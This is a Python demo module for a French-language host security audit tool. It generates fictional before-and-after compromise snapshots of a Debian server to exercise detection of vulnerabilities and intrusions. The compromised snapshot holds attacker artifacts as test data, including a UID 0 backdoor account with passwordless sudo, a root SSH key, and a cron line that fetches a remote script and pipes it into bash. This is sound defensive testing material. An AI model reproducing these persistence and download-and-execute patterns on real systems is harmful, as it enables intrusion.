"""Jeu de démonstration : serveur Debian 12 FICTIF, CVE FICTIVES (CVE-2099-*), IP de documentation.

Scénario « srv-demo-web01 » :
  1. collecte de référence sur le serveur sain ;
  2. quelques semaines plus tard : serveur non redémarré, services non relancés, et un attaquant
     a obtenu un accès (compte UID 0, clé SSH, cron, service systemd, binaire `ps` remplacé,
     implant chargé depuis /dev/shm qui écoute sur 4444).

Usage :  python -m checksec.demo [dossier_sortie]
"""
from __future__ import annotations

import json
import os
import sys
import tempfile
from typing import Dict, List, Optional
from urllib.parse import parse_qs, urlparse

PKGS = [  # binaire, version, source, version source, arch
    ("bash", "5.2.15-2+b2", "bash", "5.2.15-2", "amd64"),
    ("coreutils", "9.1-1", "coreutils", "9.1-1", "amd64"),
    ("procps", "2:4.0.2-3", "procps", "2:4.0.2-3", "amd64"),
    ("libc6", "2.36-9+deb12u4", "glibc", "2.36-9+deb12u4", "amd64"),
    ("libssl3", "3.0.11-1~deb12u2", "openssl", "3.0.11-1~deb12u2", "amd64"),
    ("openssl", "3.0.11-1~deb12u2", "openssl", "3.0.11-1~deb12u2", "amd64"),
    ("nginx", "1.22.1-9", "nginx", "1.22.1-9", "amd64"),
    ("nginx-common", "1.22.1-9", "nginx", "1.22.1-9", "all"),
    ("openssh-server", "1:9.2p1-2+deb12u1", "openssh", "1:9.2p1-2+deb12u1", "amd64"),
    ("openssh-client", "1:9.2p1-2+deb12u1", "openssh", "1:9.2p1-2+deb12u1", "amd64"),
    ("sudo", "1.9.13p3-1+deb12u1", "sudo", "1.9.13p3-1+deb12u1", "amd64"),
    ("curl", "7.88.1-10+deb12u5", "curl", "7.88.1-10+deb12u5", "amd64"),
    ("libcurl4", "7.88.1-10+deb12u5", "curl", "7.88.1-10+deb12u5", "amd64"),
    ("postgresql-15", "15.6-0+deb12u1", "postgresql-15", "15.6-0+deb12u1", "amd64"),
    ("linux-image-6.1.0-18-amd64", "6.1.76-1", "linux-signed-amd64", "6.1.76+1", "amd64"),
    ("linux-image-6.1.0-25-amd64", "6.1.106-3", "linux-signed-amd64", "6.1.106+3", "amd64"),
]

# (source, version) -> avis
AFFECTED = {
    ("openssl", "3.0.11-1~deb12u2"): ["DEBIAN-CVE-2099-0001"],
    ("nginx", "1.22.1-9"): ["DSA-9001-1"],
    ("openssh", "1:9.2p1-2+deb12u1"): ["DEBIAN-CVE-2099-0003"],
    ("linux", "6.1.76-1"): ["DEBIAN-CVE-2099-0004"],
    ("sudo", "1.9.13p3-1+deb12u1"): ["DEBIAN-CVE-2099-0005"],
    ("curl", "7.88.1-10+deb12u5"): ["DEBIAN-CVE-2099-0006"],
    ("glibc", "2.36-9+deb12u4"): ["DEBIAN-CVE-2099-0007"],
}


def _v(vid, cve, pkg, fixed, vector, summary):
    rng = [{"introduced": "0"}] + ([{"fixed": fixed}] if fixed else [])
    return {"id": vid, "aliases": [cve] if vid != cve else [], "summary": summary,
            "severity": [{"type": "CVSS_V3", "score": vector}],
            "affected": [{"package": {"ecosystem": "Debian:12", "name": pkg},
                          "ranges": [{"type": "ECOSYSTEM", "events": rng}]}]}


VULNS = {v["id"]: v for v in [
    _v("DEBIAN-CVE-2099-0001", "CVE-2099-0001", "openssl", "3.0.13-1~deb12u1",
       "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H", "[FICTIF] Déni de service à distance dans le parseur X.509"),
    _v("DSA-9001-1", "CVE-2099-0002", "nginx", "1.22.1-9+deb12u1",
       "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "[FICTIF] Exécution de code à distance dans le module HTTP/2"),
    _v("DEBIAN-CVE-2099-0003", "CVE-2099-0003", "openssh", "1:9.2p1-2+deb12u3",
       "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H", "[FICTIF] Condition de course dans sshd avant authentification"),
    _v("DEBIAN-CVE-2099-0004", "CVE-2099-0004", "linux", "6.1.106-3",
       "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H", "[FICTIF] Élévation de privilèges locale (netfilter)"),
    _v("DEBIAN-CVE-2099-0005", "CVE-2099-0005", "sudo", "1.9.13p3-1+deb12u2",
       "CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H", "[FICTIF] Contournement de règle sudoers"),
    _v("DEBIAN-CVE-2099-0006", "CVE-2099-0006", "curl", None,
       "CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:L/A:N", "[FICTIF] Fuite d'en-têtes lors de redirections (option non utilisée)"),
    _v("DEBIAN-CVE-2099-0007", "CVE-2099-0007", "glibc", "2.36-9+deb12u7",
       "CVSS:3.1/AV:L/AC:H/PR:L/UI:N/S:U/C:N/I:N/A:H", "[FICTIF] Plantage de getaddrinfo"),
]}
KEV = {"catalogVersion": "demo", "vulnerabilities": [
    {"cveID": "CVE-2099-0002", "dateAdded": "2099-01-15", "knownRansomwareCampaignUse": "Known",
     "vulnerabilityName": "[FICTIF] nginx HTTP/2 RCE", "vendorProject": "nginx", "product": "nginx"}]}
EPSS = {"CVE-2099-0001": 0.35, "CVE-2099-0002": 0.94, "CVE-2099-0003": 0.02, "CVE-2099-0004": 0.004,
        "CVE-2099-0005": 0.12, "CVE-2099-0006": 0.001, "CVE-2099-0007": 0.0007}


def fake_http(url: str, data: Optional[bytes]) -> bytes:
    """Simule OSV, CISA KEV et FIRST EPSS (aucun accès réseau)."""
    if url.endswith("/v1/querybatch"):
        qs = json.loads(data)["queries"]
        return json.dumps({"results": [
            {"vulns": [{"id": i} for i in AFFECTED.get((q["package"]["name"], q["version"]), [])]} for q in qs
        ]}).encode()
    if "/v1/vulns/" in url:
        return json.dumps(VULNS[url.rsplit("/", 1)[1]]).encode()
    if "known_exploited" in url:
        return json.dumps(KEV).encode()
    if "epss" in url:
        cves = parse_qs(urlparse(url).query)["cve"][0].split(",")
        return json.dumps({"data": [{"cve": c, "epss": str(EPSS[c]), "percentile": str(min(0.999, EPSS[c] * 1.4 + 0.3)),
                                     "date": "2099-02-01"} for c in cves if c in EPSS]}).encode()
    raise OSError(f"URL inattendue : {url}")


H = {  # empreintes SHA-256 fictives
    "ps_ok": "a" * 64, "ps_bad": "b" * 64, "passwd_ok": "c" * 64, "passwd_bad": "d" * 64,
    "sshd": "e" * 64, "sudo": "f" * 64, "pam": "1" * 64, "unit": "2" * 64,
}


def _collection(compromised: bool, collected_at: str) -> str:
    s: List[str] = []
    sec = lambda n: s.append(f"\n@@@SECTION {n}")  # noqa: E731
    sec("meta")
    s += ["collector_version=1.0.0", f"collected_at={collected_at}", "hostname=srv-demo-web01", "uid=0",
          "integrity_enabled=1", "pkg_manager=dpkg"]
    sec("os_release")
    s += ['PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"', 'NAME="Debian GNU/Linux"', 'VERSION_ID="12"',
          "ID=debian"]
    sec("kernel")
    s += ["running=6.1.0-18-amd64", "arch=x86_64", "uptime_seconds=8467200"]
    sec("kernels_installed")
    s += ["6.1.0-18-amd64"] + (["6.1.0-25-amd64"] if compromised else [])
    sec("reboot_required")
    if compromised:
        s += ["flag=1", "pkg=linux-image-6.1.0-25-amd64", "pkg=libssl3"]
    sec("packages")
    for p in PKGS:
        if not compromised and p[0] == "linux-image-6.1.0-25-amd64":
            continue
        s.append("deb\t" + "\t".join(p))
    sec("security_updates")
    s.append("apt_lists_mtime=4075261200")
    if compromised:
        s += ["apt Inst libssl3 [3.0.11-1~deb12u2] (3.0.13-1~deb12u1 Debian-Security:12/stable-security [amd64])",
              "apt Inst openssl [3.0.11-1~deb12u2] (3.0.13-1~deb12u1 Debian-Security:12/stable-security [amd64])",
              "apt Inst nginx [1.22.1-9] (1.22.1-9+deb12u1 Debian-Security:12/stable-security [amd64])",
              "apt Inst tzdata [2024a-0+deb12u1] (2025b-0+deb12u1 Debian:12.9/stable [all])"]
    sec("listening")
    s += ['tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=812,fd=3))',
          'tcp   LISTEN 0 511 0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=1020,fd=6),("nginx",pid=1021,fd=6))',
          'tcp   LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=1020,fd=7),("nginx",pid=1021,fd=7))',
          'tcp   LISTEN 0 244 127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=640,fd=5))']
    if compromised:
        s.append('tcp   LISTEN 0 5 0.0.0.0:4444 0.0.0.0:* users:(("kworkerd",pid=3311,fd=4))')
    sec("listening_procs")
    s += ["640\t/usr/lib/postgresql/15/bin/postgres\tpostgresql-15", "812\t/usr/sbin/sshd\topenssh-server",
          "1020\t/usr/sbin/nginx\tnginx", "1021\t/usr/sbin/nginx\tnginx"]
    if compromised:
        s.append("3311\t/var/tmp/.font-unix/kworkerd\t")
    sec("stale_processes")
    if compromised:
        s += ["1020\tnginx\t/usr/sbin/nginx\t/usr/lib/x86_64-linux-gnu/libssl.so.3",
              "1020\tnginx\t/usr/sbin/nginx\t/usr/lib/x86_64-linux-gnu/libcrypto.so.3",
              "1021\tnginx\t/usr/sbin/nginx\t/usr/lib/x86_64-linux-gnu/libssl.so.3",
              "3311\tkworkerd\t/var/tmp/.font-unix/kworkerd\t/dev/shm/.l.so"]
    sec("passwd")
    s += ["root:x:0:0:root:/root:/bin/bash", "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
          "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin",
          "postgres:x:110:118:PostgreSQL administrator:/var/lib/postgresql:/bin/bash",
          "deploy:x:1000:1000:Deploy:/home/deploy:/bin/bash", "audit:x:1001:1001::/home/audit:/bin/sh"]
    if compromised:
        s.append("sysbackup:x:0:0::/root:/bin/bash")
    sec("group")
    s += ["root:x:0:", "sudo:x:27:deploy", "adm:x:4:", "audit:x:1001:"]
    sec("account_status")
    s += ["root\tlocked", "daemon\tlocked", "www-data\tlocked", "postgres\tlocked", "deploy\tset", "audit\tlocked"]
    if compromised:
        s.append("sysbackup\tset")
    sec("sudoers")
    s += ["@@@FILE /etc/sudoers", "Defaults env_reset", "root ALL=(ALL:ALL) ALL", "%sudo ALL=(ALL:ALL) ALL",
          "@includedir /etc/sudoers.d", "", "@@@FILE /etc/sudoers.d/50-audit",
          "audit ALL=(root) NOPASSWD: /usr/local/sbin/audit-collect", ""]
    if compromised:
        s += ["@@@FILE /etc/sudoers.d/90-backup", "sysbackup ALL=(ALL) NOPASSWD: ALL", ""]
    sec("ssh_keys")
    s += ["deploy\t/home/deploy/.ssh/authorized_keys\tSHA256:DEMOdeployKEYfingerprint000000000000000000\t1111aaaa2222bbbb",
          "audit\t/home/audit/.ssh/authorized_keys\tSHA256:DEMOauditKEYfingerprint0000000000000000000\t3333cccc4444dddd"]
    if compromised:
        s.append("root\t/root/.ssh/authorized_keys\tSHA256:DEMOunknownKEYfingerprint00000000000000000\t9999eeee8888ffff")
    sec("sshd_effective")
    s += ["port 22", "permitrootlogin yes", "passwordauthentication yes", "permitemptypasswords no",
          "x11forwarding no"]
    sec("cron")
    s += ["@@@FILE /etc/crontab", "SHELL=/bin/sh", "17 * * * * root cd / && run-parts --report /etc/cron.hourly", "",
          "@@@FILE /etc/cron.d/certbot", "0 */12 * * * root certbot -q renew", ""]
    if compromised:
        s += ["@@@FILE /etc/cron.d/sys-update", "*/10 * * * * root curl -s http://203.0.113.50/u.sh | bash", ""]
    sec("systemd_units")
    if compromised:
        s.append(f"{H['unit']}\t/etc/systemd/system/kworker.service")
    sec("systemd_enabled")
    s += ["cron.service enabled enabled", "nginx.service enabled enabled", "ssh.service enabled enabled",
          "postgresql.service enabled enabled"]
    if compromised:
        s.append("kworker.service enabled enabled")
    sec("ld_preload")
    sec("file_hashes")
    s += [f"{H['passwd_bad' if compromised else 'passwd_ok']}  /etc/passwd",
          f"{H['sudo']}  /etc/sudoers", f"{H['pam']}  /etc/pam.d/common-auth", f"{H['sshd']}  /usr/sbin/sshd",
          f"{H['ps_bad' if compromised else 'ps_ok']}  /usr/bin/ps"]
    sec("integrity")
    s += ["tool=dpkg --verify", "??5?????? c /etc/nginx/nginx.conf", "missing     /usr/share/doc/nginx/README.gz"]
    if compromised:
        s.append("??5??????   /usr/bin/ps")
    sec("unmanaged_software")
    s += ["/opt/app/bin/server", "/opt/app/lib/log4j-core-2.14.1.jar"]
    sec("containers")
    s.append("\n@@@END")
    return "\n".join(s) + "\n"


def baseline_collection() -> str:
    return _collection(False, "2099-01-05T09:00:00Z")


def current_collection() -> str:
    return _collection(True, "2099-02-20T09:00:00Z")


VEX_DOC = {
    "@context": "https://openvex.dev/ns/v0.2.0", "@id": "https://example.invalid/vex/srv-demo-web01",
    "author": "Équipe sécurité (démo)", "timestamp": "2099-02-01T00:00:00Z", "version": 1,
    "statements": [{
        "vulnerability": {"name": "CVE-2099-0006"}, "products": [{"@id": "pkg:deb/debian/curl"}],
        "status": "not_affected", "justification": "vulnerable_code_not_in_execute_path",
        "impact_statement": "L'option de suivi des redirections n'est utilisée par aucun script du serveur.",
        "expires": "2099-06-30"}],
}
ACCEPT_DOC = {"accept": [{
    "key": "hardening:sshd:passwordauthentication", "host": "srv-demo-web01",
    "justification": "Migration vers authentification par clés planifiée (ticket SEC-142)",
    "by": "Responsable infra (démo)", "expires": "2099-03-31"}]}


def build(out_dir: str):
    """Génère référence + rapport de démonstration ; retourne (résultat, chemin de base des rapports)."""
    from . import baseline as bl
    from . import cli, engine
    from .collection import parse
    from .feeds import Feeds

    work = tempfile.mkdtemp(prefix="checksec-demo-")
    feeds = Feeds(os.path.join(work, "cache"), http=fake_http)
    base_col = parse(baseline_collection())
    base_res = engine.run(base_col, feeds)
    bpath = os.path.join(work, "baseline.json")
    bl.save(bpath, base_col, base_res["_snapshot"], note="Validation initiale (démo)")
    vex = os.path.join(work, "vex.json")
    acc = os.path.join(work, "accept.json")
    with open(vex, "w", encoding="utf-8") as fh:
        json.dump(VEX_DOC, fh)
    with open(acc, "w", encoding="utf-8") as fh:
        json.dump(ACCEPT_DOC, fh)
    from datetime import date
    cur = parse(current_collection())
    import checksec.exceptions as ex
    orig = ex.apply
    ex.apply = lambda f, v, a, h, today=None: orig(f, v, a, h, today=date(2099, 2, 20))  # dates fictives
    try:
        res = engine.run(cur, Feeds(os.path.join(work, "cache"), http=fake_http), baseline_path=bpath,
                         vex_path=vex, accept_path=acc, now=4075347600.0)  # 2099-02-20
    finally:
        ex.apply = orig
    return res, cli.write_outputs(res, cur, out_dir, demo=True)


if __name__ == "__main__":
    result, base = build(sys.argv[1] if len(sys.argv) > 1 else "examples")
    print(f"{result['verdict_label']} — {base}.html")
